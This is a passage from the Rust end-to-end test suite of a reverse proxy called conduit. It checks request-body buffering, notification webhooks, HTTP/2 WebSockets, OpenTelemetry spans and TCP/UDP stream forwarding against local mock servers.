        assert!(
            s.header_at >= last,
            "buffered, chunked {chunked}: header came early"
        );
    }
    // Streamed (off), a declared length over the size, and gRPC: the header comes first.
    for (host, extra) in [
        ("stream.test", ""),
        ("small.test", ""),
        ("buf.test", "Content-Type: application/grpc\r\n"),
    ] {
        let (status, answer, last) = slow_upload(http_port, host, extra, &body, false);
        assert_eq!((status, answer), (200, want(&body)), "{host} {extra:?}");
        let s = last_seen(host);
        assert!(
            s.header_at < last,
            "{host} {extra:?}: the body was held back"
        );
    }
    // A chunked body over the size: its start is held, the rest streams.
    let (status, answer, last) = slow_upload(http_port, "small.test", "", &body, true);
    assert_eq!((status, answer), (200, want(&body)));
    assert!(last_seen("small.test").header_at < last);

    // Expect: 100-continue is answered by conduit, and not passed on.
    let (status, answer, last) = slow_upload(
        http_port,
        "buf.test",
        "Expect: 100-continue\r\n",
        &body,
        false,
    );
    assert_eq!((status, answer), (200, want(&body)));
    let s = last_seen("buf.test");
    assert!(s.header_at >= last && !s.expect, "{s:?}");

    // Over max_body_size while buffering: 413, and the upstream never hears of it.
    let before = seen.lock().unwrap().len();
    let (status, _, _) = slow_upload(http_port, "limit.test", "", &body, true);
    // The 413 may be lost to the reset of a connection whose body was cut off; the access
    // log has it either way.
    assert!(status == 413 || status == 0, "{status}");
    wait_until("the 413 in the access log", Duration::from_secs(5), || {
        std::fs::read_to_string(dir.join("access.log"))
            .unwrap_or_default()
            .lines()
            .any(|l| l.contains("\"limit.test\"") && l.contains("\"status\":413"))
    });
    assert_eq!(seen.lock().unwrap().len(), before);
    let journal = std::fs::read_to_string(dir.join("conduit.log")).unwrap();
    assert!(!journal.contains("ERROR"), "{journal}");

    // From an HTTP/2 client (with and without a content-length), to HTTP/1.1 and h2c upstreams.
    for host in ["buf.test", "h2.test", "h2s.test"] {
        for with_length in [true, false] {
            let (status, answer, last) = slow_upload_h2(http_port, host, &body, with_length);
            assert_eq!(
                (status, answer),
                (200, want(&body)),
                "{host}, length {with_length}"
            );
            let early = last_seen(host).header_at < last;
            assert_eq!(early, host == "h2s.test", "{host}, length {with_length}");
        }
    }
    // HTTP/1.1 to the h2c upstream, Expect answered by conduit.
    let (status, answer, last) = slow_upload(
        http_port,
        "h2.test",
        "Expect: 100-continue\r\n",
        &body,
        true,
    );
    assert_eq!((status, answer), (200, want(&body)));
    let s = last_seen("h2.test");
    assert!(s.header_at >= last && !s.expect, "{s:?}");

    // A dead backend: the next one gets the whole buffered body.
    for i in 0..4 {
        let body = noise(150 * 1024, 10 + i);
        let (status, answer, _) = slow_upload(http_port, "retry.test", "", &body, i % 2 == 1);
        assert_eq!((status, answer), (200, want(&body)), "attempt {i}");
        assert_eq!(last_seen("retry.test").len, body.len());
    }

    // Past request_body_memory the body goes to a file in request_body_temp_dir: the same
    // behaviour (whole body, header after the last piece), over HTTP/1 and HTTP/2, to HTTP/1
    // and h2c upstreams, and again to the next backend after a dead one.
    let metric_of = |place: &str| {
        let m = http(admin, "localhost", "/metrics", &[]).body;
        metric(
            &m,
            "conduit_request_bodies_buffered_total",
            &[&format!("where=\"{place}\"")],
        )
        .unwrap_or(0.0)
    };
    let in_memory = metric_of("memory");
    assert!(in_memory >= 10.0, "{in_memory}");
    assert_eq!(metric_of("file"), 0.0);
    for chunked in [false, true] {
        for host in ["spill.test", "h2-spill.test"] {
            let (status, answer, last) = slow_upload(http_port, host, "", &body, chunked);
            assert_eq!(
                (status, answer),
                (200, want(&body)),
                "{host} chunked {chunked}"
            );
            let s = last_seen(host);
            assert!(s.header_at >= last && s.len == body.len(), "{host}: {s:?}");
        }
    }
    for with_length in [true, false] {
        let (status, answer, last) = slow_upload_h2(http_port, "spill.test", &body, with_length);
        assert_eq!(
            (status, answer),
            (200, want(&body)),
            "h2, length {with_length}"
        );
        assert!(last_seen("spill.test").header_at >= last);
    }
    for i in 0..4 {
        let body = noise(300 * 1024, 20 + i);
        let (status, answer, _) = slow_upload(http_port, "retry-spill.test", "", &body, i % 2 == 1);
        assert_eq!((status, answer), (200, want(&body)), "spilled attempt {i}");
        assert_eq!(last_seen("retry-spill.test").len, body.len());
    }
    // A body under the memory size stays in memory on the same site.
    let small = noise(8 * 1024, 30);
    let (status, answer, _) = slow_upload(http_port, "spill.test", "", &small, false);
    assert_eq!((status, answer), (200, want(&small)));
    assert_eq!(metric_of("file"), 10.0);
    assert_eq!(metric_of("memory"), in_memory + 1.0);
    // The files have no name: nothing is ever left in the directory.
    assert_eq!(std::fs::read_dir(dir.join("body")).unwrap().count(), 0);
    let journal = std::fs::read_to_string(dir.join("conduit.log")).unwrap();
    assert!(!journal.contains("ERROR"), "{journal}");
}

/// One request a notify target received: its path, headers (lower-case names) and body.
#[derive(Clone, Debug)]
struct Hook {
    path: String,
    headers: HashMap<String, String>,
    body: String,
}

/// A notify target: records every request and answers 200.
fn hook_server() -> (u16, Arc<Mutex<Vec<Hook>>>) {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let seen = Arc::new(Mutex::new(Vec::new()));
    let keep = seen.clone();
    thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            let keep = keep.clone();
            thread::spawn(move || {
                let mut reader = BufReader::new(stream.try_clone().unwrap());
                let mut line = String::new();
                if reader.read_line(&mut line).unwrap_or(0) == 0 {
                    return;
                }
                let path = line.split(' ').nth(1).unwrap_or("").to_string();
                let mut headers = HashMap::new();
                loop {
                    line.clear();
                    if reader.read_line(&mut line).unwrap_or(0) == 0 || line == "\r\n" {
                        break;
                    }
                    if let Some((k, v)) = line.trim_end().split_once(':') {
                        headers.insert(k.to_ascii_lowercase(), v.trim().to_string());
                    }
                }
                let len = headers
                    .get("content-length")
                    .and_then(|v| v.parse().ok())
                    .unwrap_or(0);
                let mut body = vec![0; len];
                reader.read_exact(&mut body).unwrap();
                keep.lock().unwrap().push(Hook {
                    path,
                    headers,
                    body: String::from_utf8_lossy(&body).into_owned(),
                });
                let mut stream = stream;
                let _ = stream.write_all(
                    b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok",
                );
            });
        }
    });
    (port, seen)
}

/// An upstream whose `/health` answers 200 or 503 as `healthy` says.
fn switchable_upstream(healthy: Arc<AtomicBool>) -> u16 {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            let healthy = healthy.clone();
            thread::spawn(move || {
                let mut reader = BufReader::new(stream.try_clone().unwrap());
                let mut stream = stream;
                let mut line = String::new();
                loop {
                    line.clear();
                    if reader.read_line(&mut line).unwrap_or(0) == 0 {
                        return;
                    }
                    if line == "\r\n" {
                        let status = if healthy.load(Ordering::SeqCst) {
                            "200 OK"
                        } else {
                            "503 Service Unavailable"
                        };
                        let reply = format!("HTTP/1.1 {status}\r\nContent-Length: 2\r\n\r\nok");
                        if stream.write_all(reply.as_bytes()).is_err() {
                            return;
                        }
                    }
                }
            });
        }
    });
    port
}

#[test]
fn notify() {
    let dir = test_dir("notify");
    let (hook, seen) = hook_server();
    let healthy = Arc::new(AtomicBool::new(true));
    let backend = switchable_upstream(healthy.clone());
    let (http_port, admin) = (free_port(), free_port());
    // Valid for 30 days: inside a 45-day certificate_expiry.
    let (cert, key) = self_signed(&dir, "app", &["app.notify.test"]);
    std::fs::write(dir.join("ntfy.token"), "tk_e2e\n").unwrap();
    let config = |targets: &str| {
        format!(
            r#"
server:
  threads: 1
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
admin:
  listen: "127.0.0.1:{admin}"
tls:
  certs:
    - {{ name: app, cert: {cert}, key: {key} }}
notify:
  name: e2e-gw
  certificate_expiry: 45d
  targets:
{targets}
upstreams:
  app:
    backends: [http://127.0.0.1:{backend}]
    health_check: {{ path: /health, interval: 200ms, timeout: 200ms, rise: 1, fall: 1 }}
sites:
  - id: app
    hosts: [app.notify.test]
    upstream: app
"#,
            d = dir.display(),
            cert = cert.display(),
            key = key.display(),
        )
    };
    let targets = format!(
        "    - url: http://127.0.0.1:{hook}/json\n    \
         - {{ url: http://127.0.0.1:{hook}/ntfy, format: ntfy, token_file: {d}/ntfy.token, events: [backend_down, backend_up] }}\n    \
         - {{ url: http://127.0.0.1:{hook}/slack, format: slack, events: [reload_failed] }}",
        d = dir.display()
    );
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(&cfg_path, config(&targets)).unwrap();

    // `conduit notify-test`: a message to every target, a line for each.
    let out = Command::new(env!("CARGO_BIN_EXE_conduit"))
        .args(["notify-test", "-c"])
        .arg(&cfg_path)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        out.status.success(),
        "{stdout}{}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert_eq!(
        stdout.matches("http://127.0.0.1: sent (HTTP 200)").count(),
        3,
        "{stdout}"
    );
    assert_eq!(seen.lock().unwrap().len(), 3);
    let dead = dir.join("dead.yaml");
    std::fs::write(
        &dead,
        config(&format!("    - url: http://127.0.0.1:{}/x", free_port())),
    )
    .unwrap();
    let out = Command::new(env!("CARGO_BIN_EXE_conduit"))
        .args(["notify-test", "-c"])
        .arg(&dead)
        .output()
        .unwrap();
    assert!(!out.status.success());
    assert!(String::from_utf8_lossy(&out.stderr).contains("not delivered to http://127.0.0.1"));
    seen.lock().unwrap().clear();

    let _proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    let received = |path: &str, needle: &str| -> Vec<Hook> {
        seen.lock()
            .unwrap()
            .iter()
            .filter(|h| h.path == path && h.body.contains(needle))
            .cloned()
            .collect()
    };
    let wait = |path: &str, needle: &str| -> Hook {
        wait_until(&format!("{path} {needle}"), Duration::from_secs(30), || {
            !received(path, needle).is_empty()
        });
        received(path, needle).remove(0)
    };

    // 1. The certificate with less than certificate_expiry left, shortly after start.
    let m = wait("/json", "certificate_expiring");
    let v: serde_json::Value = serde_json::from_str(&m.body).unwrap();
    assert_eq!(m.headers["content-type"], "application/json");
    assert_eq!(v["name"], "e2e-gw");
    let e = &v["events"][0];
    assert_eq!(e["certificate"], "app");
    assert_eq!(e["names"][0], "app.notify.test");
    assert!(
        e["message"].as_str().unwrap().contains("in 29 days")
            || e["message"].as_str().unwrap().contains("in 30 days"),
        "{e}"
    );

    // 2. The backend fails its health check: JSON and ntfy hear of it, Slack (reloads
    // only) does not.
    healthy.store(false, Ordering::SeqCst);
    let label = format!("127.0.0.1:{backend}");
    let m = wait("/json", "backend_down");
    let v: serde_json::Value = serde_json::from_str(&m.body).unwrap();
    assert_eq!(v["events"][0]["pool"], "app");
    assert_eq!(v["events"][0]["backend"], label.as_str());
    assert_eq!(v["events"][0]["severity"], "warning");
    let m = wait("/ntfy", "failed its health checks");
    assert_eq!(m.headers["title"], "e2e-gw: Backend down");
    assert_eq!(m.headers["priority"], "high");
    assert_eq!(m.headers["authorization"], "Bearer tk_e2e");
    assert_eq!(
        m.body,
        format!("pool app: backend {label} failed its health checks")
    );

    // 3. Back again.
    healthy.store(true, Ordering::SeqCst);
    wait("/json", "backend_up");
    let m = wait("/ntfy", "healthy again");
    assert_eq!(m.headers["priority"], "default");
    assert_eq!(m.headers["tags"], "white_check_mark");

    // 4. A reload that fails: the running configuration is kept, and said so.
    std::fs::write(&cfg_path, config(&targets) + "bogus_key: 1\n").unwrap();
    signal(_proxy.child.id(), "-HUP");
    let m = wait("/slack", "Reload failed");
    let v: serde_json::Value = serde_json::from_str(&m.body).unwrap();
    let text = v["text"].as_str().unwrap();
    assert!(text.starts_with("*e2e-gw: Reload failed*\n"), "{text}");
    assert!(
        text.contains("bogus_key") && text.ends_with("the running configuration is kept"),
        "{text}"
    );
    wait("/json", "reload_failed");
    assert_eq!(http(http_port, "app.notify.test", "/", &[]).status, 200);

    // Each target got only what it asked for, and every message is counted.
    let all = seen.lock().unwrap().clone();
    assert!(
        all.iter()
            .filter(|h| h.path == "/slack")
            .all(|h| h.body.contains("Reload failed"))
    );
    assert!(
        all.iter()
            .filter(|h| h.path == "/ntfy")
            .all(|h| h.body.contains("backend"))
    );
    let m = http(admin, "localhost", "/metrics", &[]).body;
    assert_eq!(
        metric(&m, "conduit_notify_messages_total", &["result=\"sent\""]),
        Some(all.len() as f64),
        "{all:?}"
    );
}

/// A WebSocket over HTTP/2 (RFC 8441): an extended CONNECT on an h2c connection, answered
/// 200, then DATA both ways. Returns the response status and its headers, and the stream.
async fn h2_websocket_open(
    h2: &mut h2::client::SendRequest<bytes::Bytes>,
    host: &str,
) -> (
    u16,
    http::HeaderMap,
    Option<(h2::RecvStream, h2::SendStream<bytes::Bytes>)>,
) {
    let req = http::Request::builder()
        .method(http::Method::CONNECT)
        .uri(format!("http://{host}/socket"))
        .extension(h2::ext::Protocol::from("websocket"))
        .header("sec-websocket-version", "13")
        .header("sec-websocket-protocol", "chat")
        .body(())
        .unwrap();
    let (resp, send) = h2.send_request(req, false).unwrap();
    let resp = resp.await.unwrap();
    let status = resp.status().as_u16();
    let headers = resp.headers().clone();
    let open = (status == 200).then(|| (resp.into_body(), send));
    (status, headers, open)
}

async fn h2_echo(recv: &mut h2::RecvStream, send: &mut h2::SendStream<bytes::Bytes>, msg: &[u8]) {
    send.send_data(bytes::Bytes::copy_from_slice(msg), false)
        .unwrap();
    let mut got = Vec::new();
    while got.len() < msg.len() {
        let chunk = tokio::time::timeout(Duration::from_secs(5), recv.data())
            .await
            .expect("echo in time")
            .expect("stream open")
            .unwrap();
        let _ = recv.flow_control().release_capacity(chunk.len());
        got.extend_from_slice(&chunk);
    }
    assert_eq!(got, msg);
}

#[test]
fn h2_websocket() {
    let dir = test_dir("h2-websocket");
    let (up, heads) = upgrade_upstream();
    let (http_port, admin, plain_port) = (free_port(), free_port(), free_port());
    let config = |port: u16, admin: u16, on: bool, name: &str| {
        let path = dir.join(name);
        std::fs::write(
            &path,
            format!(
                r#"
server:
  threads: 2
  pid_file: {d}/{name}.pid
  upgrade_sock: {d}/{name}.sock
listen:
  http: ["127.0.0.1:{port}"]
  h2c: true
  h2_websocket: {on}
admin:
  listen: "127.0.0.1:{admin}"
access_log:
  path: {d}/{name}.access.log
sites:
  - id: ws
    hosts: [ws.test]
    upstream: http://127.0.0.1:{up}
  - id: closed
    hosts: [closed.test]
    upstream: http://127.0.0.1:{up}
    upgrade: off
"#,
                d = dir.display()
            ),
        )
        .unwrap();
        path
    };
    let on = config(http_port, admin, true, "on");
    let off = config(plain_port, free_port(), false, "off");
    let _proxy = Proxy {
        child: spawn(&on, &[], "on.log"),
        dir: dir.clone(),
    };
    let _plain = Proxy {
        child: spawn(&off, &[], "off.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    wait_for_port(plain_port);
    let rt = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .unwrap();
    rt.block_on(async {
        let connect = |port: u16| async move {
            let tcp = tokio::net::TcpStream::connect(("127.0.0.1", port))
                .await
                .unwrap();
            let (h2, conn) = h2::client::handshake(tcp).await.unwrap();
            tokio::spawn(async move {
                let _ = conn.await;
            });
            let mut h2 = h2.ready().await.unwrap();
            // The server's SETTINGS have arrived once a first answer has.
            let (resp, _) = h2
                .send_request(
                    http::Request::builder()
                        .uri("http://ws.test/first")
                        .body(())
                        .unwrap(),
                    true,
                )
                .unwrap();
            assert_eq!(resp.await.unwrap().status(), 200);
            h2.ready().await.unwrap()
        };
        // Without listen.h2_websocket the server does not offer it, so clients never try.
        let plain = connect(plain_port).await;
        assert!(!plain.is_extended_connect_protocol_enabled());

        let mut h2 = connect(http_port).await;
        assert!(h2.is_extended_connect_protocol_enabled());
        // Two WebSockets at once on the one connection, each echoed on its own.
        let (status, headers, open) = h2_websocket_open(&mut h2, "ws.test").await;
        assert_eq!(status, 200);
        assert!(headers.get("sec-websocket-accept").is_none(), "{headers:?}");
        let (mut recv1, mut send1) = open.unwrap();
        let (status, _, open) = h2_websocket_open(&mut h2, "ws.test").await;
        assert_eq!(status, 200);
        let (mut recv2, mut send2) = open.unwrap();
        h2_echo(&mut recv1, &mut send1, b"first socket").await;
        h2_echo(&mut recv2, &mut send2, b"second socket").await;
        let big: Vec<u8> = (0..200_000u32).map(|i| (i % 251) as u8).collect();
        h2_echo(&mut recv1, &mut send1, &big).await;
        h2_echo(&mut recv2, &mut send2, b"still here").await;
        // The client ends its stream: the upstream connection closes, the stream ends.
        send1.send_data(bytes::Bytes::new(), true).unwrap();
        tokio::time::timeout(Duration::from_secs(5), async {
            while let Some(chunk) = recv1.data().await {
                match chunk {
                    Ok(d) => assert!(d.is_empty(), "data after the end: {d:?}"),
                    Err(_) => break,
                }
            }
        })
        .await
        .expect("the stream ends");
        h2_echo(&mut recv2, &mut send2, b"unaffected").await;
        send2.send_data(bytes::Bytes::new(), true).unwrap();

        // A site with upgrade: off has no WebSockets, over HTTP/2 either.
        let (status, _, _) = h2_websocket_open(&mut h2, "closed.test").await;
        assert_eq!(status, 400);
        // Ordinary requests on the same connection are unaffected.
        let (resp, _) = h2
            .send_request(
                http::Request::builder()
                    .uri("http://ws.test/plain")
                    .body(())
                    .unwrap(),
                true,
            )
            .unwrap();
        assert_eq!(resp.await.unwrap().status(), 200);
    });

    // The upstream saw ordinary HTTP/1.1 WebSocket handshakes.
    let heads = heads.lock().unwrap().clone();
    let ws: Vec<&String> = heads
        .iter()
        .filter(|h| h.starts_with("GET /socket "))
        .collect();
    assert_eq!(ws.len(), 2, "{heads:?}");
    for h in ws {
        assert!(h.starts_with("GET /socket HTTP/1.1\r\n"), "{h}");
        assert_eq!(head_value(h, "upgrade").as_deref(), Some("websocket"));
        assert_eq!(head_value(h, "connection").as_deref(), Some("Upgrade"));
        assert_eq!(
            head_value(h, "sec-websocket-version").as_deref(),
            Some("13")
        );
        assert_eq!(
            head_value(h, "sec-websocket-protocol").as_deref(),
            Some("chat")
        );
        assert_eq!(head_value(h, "host").as_deref(), Some("ws.test"));
        let key = head_value(h, "sec-websocket-key").unwrap();
        assert_eq!(
            openssl::base64::decode_block(&key).unwrap().len(),
            16,
            "{h}"
        );
        assert!(
            head_value(h, "content-length").is_none()
                && head_value(h, "transfer-encoding").is_none(),
            "{h}"
        );
    }
    let keys: BTreeSet<_> = heads
        .iter()
        .filter_map(|h| head_value(h, "sec-websocket-key"))
        .collect();
    assert_eq!(keys.len(), 2, "a fresh key each");
    wait_until("both WebSockets counted", Duration::from_secs(5), || {
        let m = http(admin, "localhost", "/metrics", &[]).body;
        metric(&m, "conduit_streams_total", &["kind=\"websocket\""]) == Some(2.0)
    });
    let journal = std::fs::read_to_string(dir.join("on.log")).unwrap();
    assert!(!journal.contains("ERROR"), "{journal}");
}

#[test]
fn opentelemetry() {
    let dir = test_dir("opentelemetry");
    let (collector, posts) = hook_server();
    let (up, heads) = upgrade_upstream();
    let (http_port, admin, dead) = (free_port(), free_port(), free_port());
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(
        &cfg_path,
        format!(
            r#"
server:
  threads: 2
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
admin:
  listen: "127.0.0.1:{admin}"
opentelemetry:
  endpoint: http://127.0.0.1:{collector}
  headers: {{ x-api-key: e2e-key }}
  resource: {{ deployment.environment: e2e }}
sites:
  - id: app
    hosts: [app.test]
    upstream: http://127.0.0.1:{up}
  - id: dead
    hosts: [dead.test]
    upstream: http://127.0.0.1:{dead}
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let _proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    // Every span the collector got, with its resource's attributes.
    let spans = || -> Vec<serde_json::Value> {
        posts
            .lock()
            .unwrap()
            .iter()
            .flat_map(|h| {
                assert_eq!(h.path, "/v1/traces");
                assert_eq!(h.headers["content-type"], "application/json");
                assert_eq!(h.headers["x-api-key"], "e2e-key");
                let v: serde_json::Value = serde_json::from_str(&h.body).unwrap();
                let rs = &v["resourceSpans"][0];
                let res = rs["resource"]["attributes"].to_string();
                assert!(
                    res.contains(r#"{"key":"service.name","value":{"stringValue":"conduit"}}"#),
                    "{res}"
                );
                assert!(
                    res.contains(
                        r#"{"key":"deployment.environment","value":{"stringValue":"e2e"}}"#
                    ),
                    "{res}"
                );
                rs["scopeSpans"][0]["spans"].as_array().unwrap().clone()
            })
            .collect()
    };
    let attr = |span: &serde_json::Value, key: &str| -> Option<String> {
        span["attributes"]
            .as_array()?
            .iter()
            .find(|a| a["key"] == key)
            .map(|a| {
                let v = &a["value"];
                v["stringValue"]
                    .as_str()
                    .or(v["intValue"].as_str())
                    .unwrap_or_default()
                    .to_string()
            })
    };
    let of_trace = |trace: &str| -> Vec<serde_json::Value> {
        spans()
            .into_iter()
            .filter(|s| s["traceId"] == trace)
            .collect()
    };
    let upstream_traceparent = |path: &str| {
        heads
            .lock()
            .unwrap()
            .iter()
            .rev()
            .find(|h| h.starts_with(&format!("GET {path} ")))
            .and_then(|h| head_value(h, "traceparent"))
    };

    // 1. A new trace: the upstream gets conduit's CLIENT span as its parent.
    assert_eq!(
        http(
            http_port,
            "app.test",
            "/first?q=1",
            &[("User-Agent", "e2e/1")]
        )
        .status,
        200
    );
    let tp = upstream_traceparent("/first?q=1").expect("traceparent upstream");
    let parts: Vec<&str> = tp.split('-').collect();
    assert_eq!((parts[0], parts[3]), ("00", "01"), "{tp}");
    let (trace, client_span) = (parts[1].to_string(), parts[2].to_string());
    wait_until("the first trace", Duration::from_secs(10), || {
        of_trace(&trace).len() == 2
    });
    let t = of_trace(&trace);
    let server = t.iter().find(|s| s["kind"] == 2).unwrap();
    let client = t.iter().find(|s| s["kind"] == 3).unwrap();
    assert!(server.get("parentSpanId").is_none(), "{server}");
    assert_eq!(server["name"], "GET app");
    assert_eq!(client["spanId"], client_span.as_str());
    assert_eq!(client["parentSpanId"], server["spanId"]);
    for (k, v) in [
        ("http.request.method", "GET"),
        ("url.path", "/first"),
        ("url.query", "q=1"),
        ("url.scheme", "http"),
        ("server.address", "app.test"),
        ("http.response.status_code", "200"),
        ("conduit.site", "app"),
        ("user_agent.original", "e2e/1"),
        ("client.address", "127.0.0.1"),
        ("network.protocol.version", "1.1"),
    ] {
        assert_eq!(attr(server, k).as_deref(), Some(v), "{k}: {server}");
    }
    assert_eq!(attr(client, "server.address").as_deref(), Some("127.0.0.1"));
    assert_eq!(attr(client, "server.port"), Some(up.to_string()));
    assert_eq!(
        attr(client, "http.response.status_code").as_deref(),
        Some("200")
    );
    let n = |s: &serde_json::Value, k: &str| s[k].as_str().unwrap().parse::<u64>().unwrap();
    assert!(n(server, "startTimeUnixNano") <= n(client, "startTimeUnixNano"));
    assert!(n(client, "startTimeUnixNano") < n(client, "endTimeUnixNano"));
    assert!(server.get("status").is_none());

    // 2. A sampled traceparent from the client: its trace, under its span.
    let incoming = "00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01";
    assert_eq!(
        http(
            http_port,
            "app.test",
            "/joined",
            &[("traceparent", incoming)]
        )
        .status,
        200
    );
    let tp = upstream_traceparent("/joined").unwrap();
    assert!(
        tp.starts_with("00-4bf92f3577b34da6a3ce929d0e0e4736-"),
        "{tp}"
    );
    assert!(!tp.contains("00f067aa0ba902b7"), "{tp}");
    wait_until("the joined trace", Duration::from_secs(10), || {
        of_trace("4bf92f3577b34da6a3ce929d0e0e4736").len() == 2
    });
    let t = of_trace("4bf92f3577b34da6a3ce929d0e0e4736");
    let server = t.iter().find(|s| s["kind"] == 2).unwrap();
    assert_eq!(server["parentSpanId"], "00f067aa0ba902b7");

    // 3. An unsampled one is followed: nothing recorded, the header passes on untouched.
    let unsampled = "00-11111111111111111111111111111111-2222222222222222-00";
    assert_eq!(
        http(
            http_port,
            "app.test",
            "/quiet",
            &[("traceparent", unsampled)]
        )
        .status,
        200
    );
    assert_eq!(upstream_traceparent("/quiet").as_deref(), Some(unsampled));

    // 4. A dead backend: both spans are errors.
    assert_eq!(http(http_port, "dead.test", "/", &[]).status, 502);
    wait_until("the 502's spans", Duration::from_secs(10), || {
        spans()
            .iter()
            .any(|s| attr(s, "conduit.site").as_deref() == Some("dead"))
    });
    let all = spans();
    let server = all
        .iter()
        .find(|s| attr(s, "conduit.site").as_deref() == Some("dead"))
        .unwrap();
    assert_eq!(server["status"]["code"], 2);
    assert_eq!(
        attr(server, "http.response.status_code").as_deref(),
        Some("502")
    );
    assert!(attr(server, "error.type").is_some());
    let trace = server["traceId"].as_str().unwrap();
    wait_until("the 502's client span", Duration::from_secs(10), || {
        of_trace(trace).len() == 2
    });
    let client = of_trace(trace)
        .into_iter()
        .find(|s| s["kind"] == 3)
        .unwrap();
    assert_eq!(client["status"]["code"], 2);
    assert_eq!(attr(&client, "server.port"), Some(dead.to_string()));

    // Nothing of the unsampled trace, and every span is counted as sent.
    thread::sleep(Duration::from_millis(2500));
    let all = spans();
    assert!(
        all.iter()
            .all(|s| s["traceId"] != "11111111111111111111111111111111")
    );
    let m = http(admin, "localhost", "/metrics", &[]).body;
    assert_eq!(
        metric(&m, "conduit_otel_spans_total", &["result=\"sent\""]),
        Some(all.len() as f64)
    );
    let journal = std::fs::read_to_string(dir.join("conduit.log")).unwrap();
    assert!(!journal.contains("WARN conduit::otel"), "{journal}");
}

/// A TCP server that answers every connection with `prefix` and then echoes; it records
/// the first line it gets when `first_line` (a PROXY protocol header).
fn tcp_echo(prefix: &'static str, first: Arc<Mutex<Vec<String>>>) -> u16 {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            let first = first.clone();
            thread::spawn(move || {
                let mut stream = stream;
                let _ = stream.write_all(prefix.as_bytes());
                let mut buf = [0u8; 16384];
                let mut seen_first = false;
                while let Ok(n @ 1..) = stream.read(&mut buf) {
                    let mut data = &buf[..n];
                    if !seen_first {
                        seen_first = true;
                        if data.starts_with(b"PROXY ") {
                            let end = data.windows(2).position(|w| w == b"\r\n").unwrap() + 2;
                            first
                                .lock()
                                .unwrap()
                                .push(String::from_utf8_lossy(&data[..end]).into_owned());
                            data = &data[end..];
                        }
                    }
                    if stream.write_all(data).is_err() {
                        return;
                    }
                }
                // The client finished writing: so does the echo.
            });
        }
    });
    port
}

fn udp_echo(prefix: &'static [u8]) -> u16 {
    let sock = std::net::UdpSocket::bind("127.0.0.1:0").unwrap();
    let port = sock.local_addr().unwrap().port();
    thread::spawn(move || {
        let mut buf = [0u8; 65536];
        while let Ok((n, from)) = sock.recv_from(&mut buf) {
            let mut reply = prefix.to_vec();
            reply.extend_from_slice(&buf[..n]);
            let _ = sock.send_to(&reply, from);
        }
    });
    port
}

#[test]
fn streams() {
    let dir = test_dir("streams");
    let firsts: Arc<Mutex<Vec<String>>> = Arc::default();
    let echo_a = tcp_echo("A:", firsts.clone());
    let echo_b = tcp_echo("B:", firsts.clone());
    let udp_a = udp_echo(b"UA:");
    let dead = free_port();
    let (http_port, admin) = (free_port(), free_port());
    let (tcp_port, both_port, failover_port, denied_port, pp_port, idle_port) = (
        free_port(),
        free_port(),
        free_port(),
        free_port(),
        free_port(),
        free_port(),
    );
    let cfg_path = dir.join("conduit.yaml");
    let config = |tcp_upstream: u16| {
        format!(
            r#"
server:
  threads: 2
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
admin:
  listen: "127.0.0.1:{admin}"
streams:
  - id: plain
    listen: ["127.0.0.1:{tcp_port}"]
    upstream: 127.0.0.1:{tcp_upstream}
  - id: both
    listen: ["127.0.0.1:{both_port}"]
    upstream: 127.0.0.1:{udp_a}
    protocol: udp
  - id: failover
    listen: ["127.0.0.1:{failover_port}"]
    upstream: ["127.0.0.1:{dead}", "127.0.0.1:{echo_b}"]
    connect_timeout: 2s
  - id: denied
    listen: ["127.0.0.1:{denied_port}"]
    upstream: 127.0.0.1:{echo_a}
    allow: [10.0.0.0/8]
  - id: proxied
    listen: ["127.0.0.1:{pp_port}"]
    upstream: 127.0.0.1:{echo_a}
    proxy_protocol: true
  - id: idle
    listen: ["127.0.0.1:{idle_port}"]
    upstream: 127.0.0.1:{echo_a}
    idle_timeout: 1s
sites: []
"#,
            d = dir.display()
        )
    };
    std::fs::write(&cfg_path, config(echo_a)).unwrap();
    let proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(tcp_port);
    let open = |port: u16| {
        let s = TcpStream::connect(("127.0.0.1", port)).unwrap();
        s.set_read_timeout(Some(Duration::from_secs(5))).unwrap();
        s
    };
    let read_n = |s: &mut TcpStream, n: usize| {
        let mut got = vec![0u8; n];
        s.read_exact(&mut got).unwrap();
        got
    };

    // TCP both ways, 1 MB, and a half-close that the backend sees and answers.
    let mut s = open(tcp_port);
    assert_eq!(read_n(&mut s, 2), b"A:");
    let big: Vec<u8> = (0..1_000_000u32).map(|i| (i % 253) as u8).collect();
    let writer = {
        let mut w = s.try_clone().unwrap();
        let big = big.clone();
        thread::spawn(move || {
            w.write_all(&big).unwrap();
            w.shutdown(std::net::Shutdown::Write).unwrap();
        })
    };
    let mut back = Vec::new();
    s.read_to_end(&mut back).unwrap();
    writer.join().unwrap();
    assert_eq!(back.len(), big.len());
    assert!(back == big);

    // UDP: each client its own session, replies to the right one.
    let c1 = std::net::UdpSocket::bind("127.0.0.1:0").unwrap();
